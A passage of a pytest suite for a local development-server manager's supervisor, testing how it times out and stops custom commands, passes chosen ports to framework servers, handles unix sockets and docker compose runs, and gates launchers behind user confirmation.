    assert directory.is_dir()
    _reap(gone.popen)

    second = started_session(tmp_path, record)
    assert second.adopt() == frozenset()
    assert not directory.exists()
    second.close()


# --------------------------------------------------------------------------
# LWSM-1029 — custom commands: INV-5, INV-6, INV-7
# --------------------------------------------------------------------------


class _Done:
    """Collects `run_action`'s completion, which arrives on its watcher thread."""

    def __init__(self) -> None:
        self.event = threading.Event()
        self.outcome = None

    def __call__(self, outcome) -> None:
        self.outcome = outcome
        self.event.set()


def _gone(pid: int) -> bool:
    try:
        return psutil.Process(pid).status() == psutil.STATUS_ZOMBIE
    except psutil.NoSuchProcess:
        return True


@pytest.mark.integration
def test_a_command_runs_in_the_project_with_the_child_env_and_logs_there(
    supervisor: Supervisor, project: Path, monkeypatch
) -> None:
    """INV-5 of LWSM-1029: cwd, own session, `build_child_env`, the log."""
    monkeypatch.setenv("LWSM_TEST_SECRET", "leaked")
    script = project / "report.py"
    script.write_text(
        textwrap.dedent("""
            import os
            print("cwd", os.getcwd())
            print("leader", os.getsid(0) == os.getpid())
            print("port", os.environ.get("PORT"))
            print("secret", os.environ.get("LWSM_TEST_SECRET"))
        """),
        encoding="utf-8",
    )
    done = _Done()

    supervisor.run_action(
        project,
        "demo",
        "Report",
        (sys.executable, "report.py"),
        5123,
        timeout=30,
        on_done=done,
    )

    assert done.event.wait(30), "the command never finished"
    assert done.outcome.exit_code == 0
    log_text = supervisor.log_path_for(project, "demo").read_text(encoding="utf-8")
    assert f"cwd {project.resolve()}" in log_text
    assert "leader True" in log_text
    assert "port 5123" in log_text
    assert "secret None" in log_text
    assert "--- Report: started ---" in log_text
    assert "--- Report: finished (exit 0) ---" in log_text


@pytest.mark.integration
def test_a_command_that_fails_to_start_raises_and_leaves_no_run(
    supervisor: Supervisor, project: Path
) -> None:
    """§ 6: `argv[0]` not found is reported, and nothing is left running."""
    with pytest.raises(OSError):
        supervisor.run_action(
            project,
            "demo",
            "Nope",
            ("no-such-command-lwsm",),
            None,
            timeout=30,
            on_done=_Done(),
        )
    assert not supervisor.action_running(project)


@pytest.mark.integration
@pytest.mark.parametrize("how", ["a command", "docker compose up"])
def test_a_command_whose_process_cannot_be_read_is_ended_and_the_log_says_so(
    supervisor: Supervisor, composed: Path, monkeypatch, how: str
) -> None:
    """LWSM-1644: both starts take the same steps. Nothing could stop such a
    child, so it is killed, with a limit on the wait; its log says it failed,
    is closed, and nothing is left counted as running."""
    confirmed(supervisor, composed)
    spawned: list[subprocess.Popen] = []
    waits: list[float | None] = []
    logs: list[int] = []
    real_open = supervisor._open_log

    class Recorded(subprocess.Popen):
        def __init__(self, *args, **kwargs) -> None:
            super().__init__(*args, **kwargs)
            spawned.append(self)

        def wait(self, timeout=None):
            waits.append(timeout)
            return super().wait(timeout)

    def no_handle(pid):
        raise psutil.AccessDenied(pid)

    def recording_open(path: Path) -> int:
        logs.append(real_open(path))
        return logs[-1]

    try:
        with monkeypatch.context() as patched, pytest.raises(psutil.AccessDenied):
            patched.setattr(supervisor, "_open_log", recording_open)
            patched.setattr(supervisor, "_scope", ())
            patched.setattr(supervisor_module, "scope_prefix", lambda _env: ())
            patched.setattr(subprocess, "Popen", Recorded)
            patched.setattr(psutil, "Process", no_handle)
            if how == "a command":
                supervisor.run_action(
                    composed,
                    "demo",
                    how,
                    ("sleep", "30"),
                    None,
                    timeout=30,
                    on_done=_Done(),
                )
            else:
                supervisor.compose_up(composed, "demo", UP, None, _Done())

        (child,) = spawned
        assert child.returncode is not None, "the child was left running"
        assert waits == [supervisor_module.KILL_TIMEOUT_SECONDS]
        said = supervisor.log_path_for(composed, "demo").read_text(encoding="utf-8")
        assert f"--- {how}: started ---" in said
        assert f"--- {how}: failed to start (" in said
        with pytest.raises(OSError):
            os.fstat(logs[0])
        assert not supervisor.action_running(composed)
        assert not supervisor.compose_up_running(composed)
    finally:
        for child in spawned:
            if child.poll() is None:
                os.killpg(child.pid, signal.SIGKILL)
                child.wait()


_STUBBORN = """
import os, pathlib, signal, subprocess, sys, time
signal.signal(signal.SIGTERM, signal.SIG_IGN)
IGNORE = "import signal, time; signal.signal(signal.SIGTERM, signal.SIG_IGN)"
child = subprocess.Popen([sys.executable, "-c", IGNORE + "; time.sleep(120)"])
pathlib.Path("pids.new").write_text(f"{os.getpid()} {child.pid}")
os.rename("pids.new", "pids")
time.sleep(120)
"""


def _stubborn(project: Path) -> tuple[str, ...]:
    (project / "stubborn.py").write_text(_STUBBORN, encoding="utf-8")
    return (sys.executable, "stubborn.py")


def _pids(project: Path) -> list[int]:
    assert wait_until(lambda: (project / "pids").exists()), "the command never started"
    return [int(pid) for pid in (project / "pids").read_text().split()]


class LimitClock:
    """A supervisor's clock, which a test moves past a command's limit.

    A limit short enough to wait for runs out while a loaded machine is still
    starting the command.
    """

    def __init__(self) -> None:
        self.moved = 0.0
        self.read = threading.Event()

    def __call__(self) -> float:
        now = time.monotonic() + self.moved
        self.read.set()
        return now

    def pass_limit(self, seconds: float) -> None:
        # The first reading is the watcher's, and the limit counts from it.
        assert self.read.wait(30), "nothing watches the command"
        self.moved = seconds


@pytest.mark.integration
def test_a_command_past_its_limit_is_stopped_as_a_group(
    supervisor: Supervisor, project: Path, monkeypatch
) -> None:
    """INV-6 of LWSM-1029: SIGTERM ignored, a grandchild spawned, both gone."""
    monkeypatch.setattr(supervisor_module, "GRACE_SECONDS", 0.3)
    monkeypatch.setattr(supervisor, "_clock", clock := LimitClock())
    done = _Done()

    supervisor.run_action(
        project, "demo", "Slow", _stubborn(project), None, timeout=60, on_done=done
    )
    pids = _pids(project)
    clock.pass_limit(60)

    assert done.event.wait(30), "the command was never stopped"
    assert done.outcome.timed_out
    assert all(wait_until(lambda pid=pid: _gone(pid)) for pid in pids), pids
    log_text = supervisor.log_path_for(project, "demo").read_text(encoding="utf-8")
    assert "--- Slow: stopped after 60 s ---" in log_text


@pytest.mark.integration
@pytest.mark.parametrize("what", ["command", "command at close", "compose up"])
def test_a_command_that_outlives_its_stop_is_named(
    supervisor: Supervisor, project: Path, composed: Path, monkeypatch, caplog, what
) -> None:
    """LWSM-1640 (review 05.2, 05.3). The project's log said "stopped" whatever was
    still running, and the app's own log nothing of the signals. SIGKILL is made to
    do nothing, as for a process stuck in the kernel."""
    monkeypatch.setattr(supervisor_module, "GRACE_SECONDS", 0.3)
    monkeypatch.setattr(supervisor_module, "KILL_TIMEOUT_SECONDS", 0.3)
    caplog.set_level(logging.INFO, logger="lwsm")
    done = _Done()
    with monkeypatch.context() as stuck:
        stuck.setattr(psutil.Process, "kill", lambda self: None)
        if what != "compose up":
            closing = what == "command at close"
            folder = project
            said = (
                "Slow: stopped: the app is closing"
                if closing
                else "Slow: stopped after 60 s"
            )
            monkeypatch.setattr(supervisor, "_clock", clock := LimitClock())
            supervisor.run_action(
                project,
                "demo",
                "Slow",
                _stubborn(project),
                None,
                timeout=60,
                on_done=done,
            )
            pids = _pids(folder)
            if closing:
                supervisor.close()
            else:
                clock.pass_limit(60)
        else:
            folder, said = composed, "docker compose up: stopped"
            docker = shutil.which("docker")
            assert docker is not None and str(composed.parent) in docker
            Path(docker).write_text(
                "#!/bin/sh\ntrap '' TERM\necho $$ > pids.new; mv pids.new pids\n"
                "while :; do sleep 0.05; done\n",
                encoding="utf-8",
            )
            confirmed(supervisor, composed)
            supervisor.compose_up(composed, "demo", UP, None, done)
            pids = _pids(folder)
            supervisor.stop_compose_up(composed)
        try:
            assert done.event.wait(30)
            text = supervisor.log_path_for(folder, "demo").read_text(encoding="utf-8")
        finally:
            os.killpg(pids[0], signal.SIGKILL)

    ending = next(line for line in text.splitlines() if said in line)
    assert f"{said}; still running: pid " in ending
    assert str(pids[0]) in ending
    logged = caplog.text
    for phase in (
        "asked a command of demo to end: pids [",
        "killed a command of demo: pids [",
        "a command of demo is still running: pids [",
    ):
        assert phase in logged


@pytest.mark.integration
def test_close_stops_commands_and_leaves_servers_running(
    tmp_path: Path, project: Path
) -> None:
    """INV-6 of LWSM-1029: Quit stops a command; ADR-0003 keeps the server."""
    sup = Supervisor(probe=FakeProbe(), log_dir=tmp_path / "logs")
    server_dir = tmp_path / "server"
    server_dir.mkdir()
    # Answers a USR1, which a launcher that was signalled to end does not live to do.
    write_launcher(
        server_dir,
        "trap 'touch answered' USR1\nsleep 120 &\ntouch ready\n"
        "while kill -0 $! 2>/dev/null; do wait; done\n",
    )
    sup.trust.confirm(
        server_dir, launcher_fingerprint(server_dir.resolve(), ("./start.sh",))
    )
    server = sup.start(server_dir, "server", ["./start.sh"], None)
    done = _Done()
    try:
        await_ready(server_dir)
        child = child_running(server.pid, "sleep", "120")
        sup.run_action(
            project, "demo", "Slow", _stubborn(project), None, timeout=60, on_done=done
        )
        pids = _pids(project)

        sup.close()

        assert done.event.is_set(), (
            "close returned with the command's watcher still running"
        )
        assert all(wait_until(lambda pid=pid: _gone(pid)) for pid in pids), pids
        os.kill(server.pid, signal.SIGUSR1)
        assert wait_until((server_dir / "answered").exists), "close stopped a server"
        assert _alive(child.pid), "close stopped what a server started"
    finally:
        sup.close()
        _reap(server.popen)


@pytest.mark.integration
def test_a_command_is_never_the_project_s_server(
    supervisor: Supervisor, project: Path
) -> None:
    """INV-7 of LWSM-1029: not in `running()`, and Stop does not signal it."""
    done = _Done()
    supervisor.run_action(
        project, "demo", "Slow", _stubborn(project), None, timeout=60, on_done=done
    )
    pids = _pids(project)

    assert project.resolve() not in supervisor.running()
    assert supervisor.action_running(project)
    assert supervisor.stop(project) == StopOutcome()
    assert not any(_gone(pid) for pid in pids), "Stop signalled the command"
    supervisor.close()
    assert done.event.is_set()


@pytest.mark.integration
def test_a_second_command_for_one_project_is_refused(
    supervisor: Supervisor, project: Path
) -> None:
    """§ 3: one command at a time per project, held by the supervisor too."""
    supervisor.run_action(
        project, "demo", "Slow", _stubborn(project), None, timeout=60, on_done=_Done()
    )
    _pids(project)
    with pytest.raises(AlreadyRunning):
        supervisor.run_action(
            project,
            "demo",
            "Again",
            (sys.executable, "-c", "pass"),
            None,
            timeout=60,
            on_done=_Done(),
        )


# --------------------------------------------------------------------------
# LWSM-1629 — a port the user chose, passed to a server that ignores PORT
# --------------------------------------------------------------------------

# Each command, the file the trust gate reads for it, and what a chosen port of
# 8001 adds.
PORT_TAKERS = [
    (("python3", "manage.py", "runserver"), "manage.py", ("8001",)),
    (("php", "artisan", "serve"), "artisan", ("--port=8001",)),
    (("hugo", "server"), "hugo.toml", ("--port", "8001")),
    (("bundle", "exec", "jekyll", "serve"), "Gemfile", ("--port", "8001")),
    (
        ("dotnet", "run", "--project", "site.csproj"),
        "site.csproj",
        ("--", "--urls", "http://localhost:8001"),
    ),
    (("npm", "run", "dev"), "package.json", ("--", "--port", "8001")),
]


@pytest.fixture
def recorded(project: Path, tmp_path: Path, monkeypatch):
    """Put a stand-in for every framework command on a private `PATH`, and
    return a function that starts one and reads back the command and `PORT` it
    was given. The stand-in then stays up, as a server does."""
    fake_bin = tmp_path / "bin"
    fake_bin.mkdir()
    for name in ("python3", "php", "hugo", "bundle", "dotnet", "npm"):
        program = fake_bin / name
        program.write_text(
            "#!/bin/sh\n"
            f'printf \'%s\\n\' "PORT=$PORT" {name} "$@" > ran.part\n'
            "mv ran.part ran\n"
            "exec sleep 30\n",
            encoding="utf-8",
        )
        program.chmod(0o700)
    monkeypatch.setenv("PATH", f"{fake_bin}{os.pathsep}{os.environ['PATH']}")

    def start(sup: Supervisor, argv: tuple[str, ...], port: int | None, chosen: bool):
        ran = project / "ran"
        ran.unlink(missing_ok=True)
        managed = sup.start(
            project, name="demo", argv=argv, port=port, port_chosen=chosen
        )
        assert wait_until(ran.exists), "the stand-in never ran"
        variable, *command = ran.read_text("utf-8").splitlines()
        return managed, variable, tuple(command)

    return start


def write_shape_file(project: Path, named: str) -> None:
    script = json.dumps({"scripts": {"dev": "vite"}})
    (project / named).write_text(
        script if named == "package.json" else "", encoding="utf-8"
    )


@pytest.mark.integration
@pytest.mark.parametrize(
    ("argv", "named", "added"), PORT_TAKERS, ids=[case[0][0] for case in PORT_TAKERS]
)
def test_a_chosen_port_reaches_a_server_that_ignores_PORT(
    supervisor, project: Path, recorded, caplog, argv, named, added
) -> None:
    """LWSM-1629. One confirmation, made for the command without a port, covers
    every start: the argument is outside the fingerprint. The app log shows the
    command that ran."""
    write_shape_file(project, named)
    supervisor.trust.confirm(project, launcher_fingerprint(project, argv))

    with caplog.at_level("INFO", logger="lwsm.supervisor"):
        _, variable, command = recorded(supervisor, argv, 8001, True)
    assert (variable, command) == ("PORT=8001", (*argv, *added))
    assert repr((*argv, *added)) in caplog.text
    supervisor.stop(project, grace=0.5)

    _, variable, command = recorded(supervisor, argv, 8002, True)
    moved = tuple(part.replace("8001", "8002") for part in added)
    assert (variable, command) == ("PORT=8002", (*argv, *moved))


@pytest.mark.integration
@pytest.mark.parametrize(
    ("port", "chosen", "variable"),
    [(8001, False, "PORT=8001"), (80, True, "PORT="), (None, True, "PORT=")],
    ids=["not chosen", "below 1024", "no port"],
)
@pytest.mark.parametrize(
    ("argv", "named", "added"), PORT_TAKERS, ids=[case[0][0] for case in PORT_TAKERS]
)
def test_no_argument_is_added_for_a_port_the_user_did_not_choose_or_PORT_refuses(
    supervisor, project: Path, recorded, argv, named, added, port, chosen, variable
) -> None:
    """LWSM-1629. A detected port may be a wrong guess, and the argument keeps
    `PORT`'s range (LWSM-1627)."""
    write_shape_file(project, named)
    supervisor.trust.confirm(project, launcher_fingerprint(project, argv))

    assert recorded(supervisor, argv, port, chosen)[1:] == (variable, argv)


@pytest.mark.integration
def test_php_port_is_replaced(supervisor, project: Path, recorded, caplog) -> None:
    """INV-16 of LWSM-1628. The one confirmation, given for 8080, covers the
    start; the app log shows the command that ran."""
    argv = ("php", "-S", "localhost:8080", "-t", "public")
    (project / "public").mkdir()
    write_shape_file(project, "public/index.php")
    supervisor.trust.confirm(project, launcher_fingerprint(project, argv))
    moved = ("php", "-S", "localhost:8123", "-t", "public")

    with caplog.at_level("INFO", logger="lwsm.supervisor"):
        _, variable, command = recorded(supervisor, argv, 8123, True)
    assert (variable, command) == ("PORT=8123", moved)
    assert repr(moved) in caplog.text
    supervisor.stop(project, grace=0.5)

    # A port the user did not choose, or one below 1024, leaves the command be.
    assert recorded(supervisor, argv, 8123, False)[2] == argv
    supervisor.stop(project, grace=0.5)
    assert recorded(supervisor, argv, 80, True)[2] == argv


@pytest.mark.parametrize(
    ("argv", "named", "port", "said"),
    [
        *((argv, named, 8001, 8001) for argv, named, _added in PORT_TAKERS),
        (("php", "-S", "localhost:8080"), "index.php", 8001, 8001),
        (("php", "-S", "localhost:8080"), "index.php", 8080, None),
        (("php", "-S", "localhost:8080"), "index.php", 80, None),
        (("node", "serve.mjs"), "serve.mjs", 8001, None),
    ],
    ids=[
        *(case[0][0] for case in PORT_TAKERS),
        "php -S",
        "the port it names",
        "below 1024",
        "reads PORT",
    ],
)
def test_the_question_names_the_port_that_changes_the_command(
    supervisor, project: Path, argv, named, port, said
) -> None:
    """LWSM-1628 § 4.1. The question shows the command it is bound to, so where
    the user's port makes another one run it carries that port. A Start and
    ticking start-at-login ask the same question, and the fingerprint is the
    one the command has without a port."""
    write_shape_file(project, named)
    refusals = []
    for ask in (
        lambda: supervisor.start(project, "demo", argv, port, port_chosen=True),
        lambda: supervisor.check_launcher(project, argv, port),
    ):
        with pytest.raises(LauncherUntrusted) as caught:
            ask()
        refusals.append(caught.value)

    assert [refusal.port for refusal in refusals] == [said, said]
    assert [refusal.argv for refusal in refusals] == [argv, argv]
    assert {refusal.fingerprint for refusal in refusals} == {
        launcher_fingerprint(project, argv)
    }

    # A port the app worked out itself is never put in the command.
    with pytest.raises(LauncherUntrusted) as caught:
        supervisor.start(project, "demo", argv, port)
    assert caught.value.port is None


@pytest.mark.integration
def test_the_script_judged_is_the_one_the_confirmation_read(
    supervisor, project: Path, recorded, monkeypatch
) -> None:
    """LWSM-1629: a second read of `package.json` could judge a script the user
    never confirmed, so the text comes from the fingerprint's own reading."""
    argv = ("npm", "run", "dev")
    write_shape_file(project, "package.json")
    supervisor.trust.confirm(project, launcher_fingerprint(project, argv))
    real = trust_module.launcher_confirmation

    def then_rewritten(*args):
        answer = real(*args)
        (project / "package.json").write_text(
            json.dumps({"scripts": {"dev": "node other.js"}}), encoding="utf-8"
        )
        return answer

    monkeypatch.setattr(trust_module, "launcher_confirmation", then_rewritten)

    command = recorded(supervisor, argv, 8001, True)[2]

    assert command == (*argv, "--", "--port", "8001")


@pytest.mark.integration
def test_a_server_started_with_the_port_argument_is_taken_back(
    tmp_path: Path, project: Path, recorded
) -> None:
    """LWSM-1629: a relaunch adopts by process, not by command, and a stranger's
    look at the process still finds the project. A conformance test."""
    argv = ("hugo", "server")
    write_shape_file(project, "hugo.toml")
    record = tmp_path / "started.json"
    first = started_session(tmp_path, record)
    first.trust.confirm(project, launcher_fingerprint(project, argv))
    managed, _, command = recorded(first, argv, 8001, True)
    first.close()
    second = started_session(tmp_path, record)
    try:
        assert command == (*argv, "--port", "8001")
        assert second.adopt() == {project.resolve()}
        assert second.owns_pid(project, managed.pid)
        assert looks_like(managed.pid, project)
    finally:
        second.stop(project, grace=0.5)
        second.close()
        _reap(managed.popen)


# --- LWSM-1020: a project on a unix socket ------------------------------------

SOCKET = "/run/user/1000/site.sock"


class SocketProbe:
    """SOCKET held by `holder` while `held`, beside a stranger on port 3000."""

    def __init__(self, held: bool = False, holder: int | None = None) -> None:
        self.held = held
        self.holder = holder
        self.asked: list[tuple[str, ...]] = []
        self.failure: ProbeError | None = None
        self.read = True
        self.unanswered: frozenset[str] = frozenset()

    def snapshot(self, sockets: Collection[str] = ()) -> PortSnapshot:
        self.asked.append(tuple(sockets))
        if self.failure is not None:
            raise self.failure
        return PortSnapshot(
            frozenset({3000}),
            {3000: 4200},
            sockets=frozenset({SOCKET} if self.held else ()),
            socket_holders={SOCKET: self.holder} if self.holder else {},
            sockets_read=self.read,
            sockets_unanswered=self.unanswered,
        )


def test_a_held_socket_refuses_the_start(tmp_path: Path, project: Path) -> None:
    """INV-8 of LWSM-1020: the pre-flight a port gets, asked of the socket.
    Nothing is spawned, and the holder is named."""
    probe = SocketProbe(held=True, holder=4321)
    sup = Supervisor(probe=probe, log_dir=tmp_path / "logs")
    write_launcher(project, "touch started\n")
    argv = ("./start.sh",)
    sup.trust.confirm(project, launcher_fingerprint(project, argv))
    try:
        with pytest.raises(SocketAlreadyBound) as refused:
            sup.start(project, name="demo", argv=argv, port=None, socket=SOCKET)

        assert (refused.value.path, refused.value.holder) == (SOCKET, 4321)
        assert probe.asked == [(SOCKET,)]
        assert not sup.running()
        assert not (project / "started").exists()
    finally:
        sup.close()


def test_a_start_goes_ahead_where_no_socket_can_be_read(
    tmp_path: Path, project: Path, caplog
) -> None:
    """INV-4 of LWSM-1020: not knowing is not evidence the socket is taken. The
    log line shows the path as the window does: `socket_path_ok` takes a line
    separator and a right-to-left override, which would forge or reverse one."""
    odd = "/run/a\N{LINE SEPARATOR}b\N{RIGHT-TO-LEFT OVERRIDE}.sock"
    assert socket_path_ok(odd)
    probe = SocketProbe()
    probe.read = False
    sup = Supervisor(probe=probe, log_dir=tmp_path / "logs")
    write_launcher(project, "exit 0\n")
    argv = ("./start.sh",)
    sup.trust.confirm(project, launcher_fingerprint(project, argv))
    try:
        with caplog.at_level("INFO", logger=supervisor_module.log.name):
            managed = sup.start(project, name="demo", argv=argv, port=None, socket=odd)

        assert managed.socket == odd
        (line,) = [m for m in caplog.messages if m.startswith("started")]
        assert "socket /run/a" in line
        assert "\N{LINE SEPARATOR}" not in line
        assert "\N{RIGHT-TO-LEFT OVERRIDE}" not in line
    finally:
        sup.stop(project)
        sup.close()


@pytest.mark.integration
def test_an_adopted_socket_server_keeps_its_socket(
    tmp_path: Path, project: Path
) -> None:
    """INV-15 of LWSM-1020: the socket crosses a relaunch in `started.json`, so
    stopping the adopted server still says when its socket stays held."""
    record = tmp_path / "started.json"
    probe = SocketProbe()
    first = Supervisor(
        probe=probe, log_dir=tmp_path / "logs", started=StartedStore(record)
    )
    write_launcher(project, "sleep 30 &\ntouch ready\nwait\n")
    argv = ("./start.sh",)
    first.trust.confirm(project, launcher_fingerprint(project, argv))
    managed = first.start(project, name="demo", argv=argv, port=None, socket=SOCKET)
    first.close()
    second = Supervisor(
        probe=probe, log_dir=tmp_path / "logs", started=StartedStore(record)
    )
    try:
        await_ready(project)
        (entry,) = stored(record)
        assert (entry["port"], entry["socket"]) == (None, SOCKET)
        await_older_than_a_tick(psutil.Process(managed.pid))
        second.adopt()
        assert second._registry.processes[project.resolve()].socket == SOCKET

        probe.held = True
        outcome = second.stop(project, grace=0.5)

        assert outcome.port_still_bound
        assert outcome.warning == f"demo stopped, but {SOCKET} is still in use"
    finally:
        second.close()
        _reap(managed.popen)


@pytest.mark.parametrize(
    ("held", "read", "failure", "expected"),
    [
        (False, True, None, (False, None)),
        (True, True, None, (True, f"demo stopped, but {SOCKET} is still in use")),
        (False, False, None, (False, f"could not check {SOCKET} after stopping")),
        (
            True,
            True,
            ProbeError("no table"),
            (False, f"could not check {SOCKET} after stopping: no table"),
        ),
    ],
    ids=["free", "still held", "sockets unread", "no table"],
)
def test_a_stop_reports_the_socket_and_never_the_port(
    tmp_path: Path, held, read, failure, expected
) -> None:
    """LWSM-1020 § 4.5."""
    probe = SocketProbe(held=held)
    probe.failure, probe.read = failure, read
    sup = Supervisor(probe=probe, log_dir=tmp_path / "logs")
    managed = mock.Mock(port=None, socket=SOCKET)
    managed.name = "demo"
    try:
        assert sup._port_after_stop(managed) == expected
        assert probe.asked == [(SOCKET,)]
    finally:
        sup.close()


@pytest.mark.parametrize(
    "bad", [7, "site.sock", ""], ids=["number", "relative", "empty"]
)
def test_a_started_entry_with_a_bad_socket_is_not_adopted(tmp_path: Path, bad) -> None:
    """LWSM-1020: refused whole, as an entry with a bad port is. One written
    before the key existed still loads."""
    path = tmp_path / "started.json"
    StartedStore(path).add(StartedEntry(Path("/srv/a"), "a", 4242, 1.5, None))
    document = json.loads(path.read_text("utf-8"))
    (row,) = document["started"]
    assert row["socket"] is None

    for value, loads in ((bad, False), (SOCKET, True)):
        document["started"] = [{**row, "socket": value}]
        path.write_text(json.dumps(document), encoding="utf-8")
        assert bool(StartedStore(path).entries()) is loads
    del row["socket"]
    document["started"] = [row]
    path.write_text(json.dumps(document), encoding="utf-8")
    assert StartedStore(path).entries()[0].socket is None


# --------------------------------------------------------------------------
# LWSM-1628 — a Compose project's `up`
# --------------------------------------------------------------------------

UP = ("docker", "compose", "up", "--detach")


@pytest.fixture
def composed(project: Path, tmp_path: Path, monkeypatch) -> Path:
    """A project with a Compose file, and a `docker` of its own on the PATH that
    writes what it was given and waits for a file called `finish`."""
    (project / "compose.yaml").write_text("services: {}\n", encoding="utf-8")
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    docker = bin_dir / "docker"
    docker.write_text(
        "#!/bin/sh\n"
        'echo "args $*"; echo "PORT=$PORT HOST=$DOCKER_HOST KEY=$LWSM_TEST_SECRET"\n'
        "echo $$ > pids.new; mv pids.new pids\n"
        "while [ ! -e finish ]; do sleep 0.02; done\n"
        "exit 7\n",
        encoding="utf-8",
    )
    docker.chmod(0o755)
    monkeypatch.setenv("PATH", f"{bin_dir}{os.pathsep}{os.environ['PATH']}")
    return project


def confirmed(sup: Supervisor, project: Path) -> None:
    sup.trust.confirm(project, launcher_fingerprint(project.resolve(), UP))


@pytest.mark.integration
def test_compose_up_outlives_the_app(composed: Path, tmp_path: Path) -> None:
    """INV-13 of LWSM-1628: in neither `running()` nor `started.json`, and still
    at work once the app has closed, which reports nothing."""
    record = StartedStore(tmp_path / "started.json")
    sup = Supervisor(probe=FakeProbe(), log_dir=tmp_path / "logs", started=record)
    confirmed(sup, composed)
    done = _Done()
    sup.compose_up(composed, "demo", UP, None, done)
    run = sup._ups[composed.resolve()]
    child = run.popen
    try:
        (pid,) = _pids(composed)
        assert sup.compose_up_running(composed)
        assert sup.running() == frozenset()
        assert list(record.entries()) == []

        sup.close()

        assert not _gone(pid), "close ended the start"
    finally:
        (composed / "finish").touch()
        child.wait(30)
    run.watcher.join(30)
    assert not run.watcher.is_alive()
    assert not done.event.is_set(), "its end was reported to an app that closed"


@pytest.mark.integration
def test_compose_up_runs_the_named_files_and_reports_its_end(
    supervisor: Supervisor, composed: Path, monkeypatch
) -> None:
    """LWSM-1628 § 4.7: the command, its environment, the log and the end."""
    monkeypatch.setenv("DOCKER_HOST", "unix:///x.sock")
    monkeypatch.setenv("LWSM_TEST_SECRET", "leaked")
    confirmed(supervisor, composed)
    done = _Done()

    supervisor.compose_up(composed, "demo", UP, 8123, done)
    with pytest.raises(AlreadyRunning):
        supervisor.compose_up(composed, "demo", UP, None, done)
    (composed / "finish").touch()

    assert done.event.wait(30), "the end was never reported"
    assert done.outcome == supervisor_module.ComposeOutcome(7)
    assert not supervisor.compose_up_running(composed)
    text = supervisor.log_path_for(composed, "demo").read_text(encoding="utf-8")
    assert "args compose --file compose.yaml up --detach --remove-orphans=false" in text
    assert "PORT=8123 HOST=unix:///x.sock KEY=\n" in text
    assert "docker compose up: finished (exit 7)" in text


@pytest.mark.integration
def test_a_stop_ends_compose_up_as_a_group(
    supervisor: Supervisor, composed: Path
) -> None:
    """LWSM-1628 § 4.7: ended and gone before Docker is asked to stop anything. The
    second process stands for the Compose plugin, which does the work."""
    docker = shutil.which("docker")
    assert docker is not None and str(composed.parent) in docker
    Path(docker).write_text(
        "#!/bin/sh\nsleep 60 &\necho $$ $! > pids.new; mv pids.new pids\nwait\n",
        encoding="utf-8",
    )
    confirmed(supervisor, composed)
    done = _Done()
    supervisor.compose_up(composed, "demo", UP, None, done)
    leader, plugin = _pids(composed)

    supervisor.stop_compose_up(composed)

    assert _gone(leader)
    assert wait_until(lambda: _gone(plugin))
    assert done.event.wait(30)
    assert done.outcome.stopped
    # With none at work it does nothing.
    supervisor.stop_compose_up(composed)


@pytest.mark.integration
def test_compose_up_is_ended_though_watching_it_failed(
    supervisor: Supervisor, composed: Path, monkeypatch
) -> None:
    """LWSM-1672. Left at work, it could start again what the Stop then ends."""
    confirmed(supervisor, composed)
    done = _Done()
    real, calls = supervisor._stop_action_group, []

    def fails_once(managed, grace) -> list[int]:
        calls.append(grace)
        if len(calls) == 1:
            raise RuntimeError("no answer")
        return real(managed, grace)

    monkeypatch.setattr(supervisor, "_stop_action_group", fails_once)
    supervisor.compose_up(composed, "demo", UP, None, done)
    child = supervisor._ups[composed.resolve()].popen
    (pid,) = _pids(composed)

    supervisor.stop_compose_up(composed)

    try:
        assert done.event.wait(30)
        assert wait_until(lambda: _gone(pid)), "it was left at work, unwatched"
    finally:
        (composed / "finish").touch()
        child.wait(30)


def test_the_question_knows_a_changed_project_from_a_new_one(
    supervisor: Supervisor, project: Path, composed: Path
) -> None:
    """LWSM-1636. The question said "has not been run from here before" after a
    Compose project's `.env` was edited. New, changed and withdrawn, for a
    script and for a Compose project."""

    def changed(folder: Path, argv: tuple[str, ...]) -> bool:
        with pytest.raises(LauncherUntrusted) as caught:
            supervisor.check_launcher(folder, argv)
        supervisor.trust.confirm(folder, caught.value.fingerprint)
        return caught.value.changed

    script = write_launcher(project, "exit 0\n")
    env = composed / ".env"
    for folder, argv, edited in (
        (project, ("./start.sh",), script),
        (composed, UP, env),
    ):
        assert not changed(folder, argv)
        edited.write_text("#!/bin/sh\nexit 1\n", encoding="utf-8")
        assert changed(folder, argv)
        supervisor.trust.revoke(folder)
        assert not changed(folder, argv)
        # `composed` is the same folder, so it starts with no yes too.
        supervisor.trust.revoke(folder)


def test_a_python_environment_called_env_does_not_stop_a_compose_project(
    supervisor: Supervisor, composed: Path
) -> None:
    """LWSM-1636. Compose skips a folder called `.env`; the gate refused it at
    every start. The yes given without it still stands, and a file asks again."""
    confirmed(supervisor, composed)
    (composed / ".env").mkdir()
    supervisor.check_launcher(composed, UP)

    (composed / ".env").rmdir()
    (composed / ".env").write_text("A=1\n", encoding="utf-8")
    with pytest.raises(LauncherUntrusted):
        supervisor.check_launcher(composed, UP)


@pytest.mark.parametrize(
    ("argv", "linked"), [(("./start.sh",), "start.sh"), (UP, "compose.yaml")]
)
def test_a_file_on_a_dead_mount_is_refused_and_does_not_hang(
    supervisor, tmp_path: Path, dead_mount, argv, linked
) -> None:
    """LWSM-1695. The project's folder answers; a file in it is a link to a share
    that does not. The gate asked it many times on the window's own thread.

    Dies on a gate with no limit, for a script and for a Compose file."""
    site = tmp_path / "site"
    site.mkdir()
    (site / linked).symlink_to(f"{dead_mount.path}/{linked}")

    def up() -> None:
        supervisor.compose_up(site, "site", UP, None, lambda _end: None)

    def start() -> None:
        supervisor.start(site, "site", argv, None)

    for ask in (
        lambda: supervisor.check_launcher(site, argv),
        up if argv == UP else start,
    ):
        with pytest.raises(OSError) as caught:
            ask()
        assert why(caught.value) == "a file or folder it uses did not answer in time"
    assert dead_mount.held == []
    assert supervisor.running() == frozenset()
    assert not supervisor.compose_up_running(site)


def test_compose_up_asks_the_gate_itself(
    supervisor: Supervisor, composed: Path
) -> None:
    """Start's checks take time, and the files may change under them."""
    confirmed(supervisor, composed)
    (composed / "compose.yaml").write_text("changed\n", encoding="utf-8")

    with pytest.raises(LauncherUntrusted):
        supervisor.compose_up(composed, "demo", UP, None, _Done())
    assert not supervisor.compose_up_running(composed)
    assert not (composed / "pids").exists()


@pytest.mark.integration
def test_the_compose_command_run_is_the_one_the_gate_checked(
    supervisor: Supervisor, composed: Path, monkeypatch
) -> None:
    """LWSM-1628 § 4.4: a file that appears after the gate said yes is not one
    the user confirmed, so it is not named."""
    confirmed(supervisor, composed)
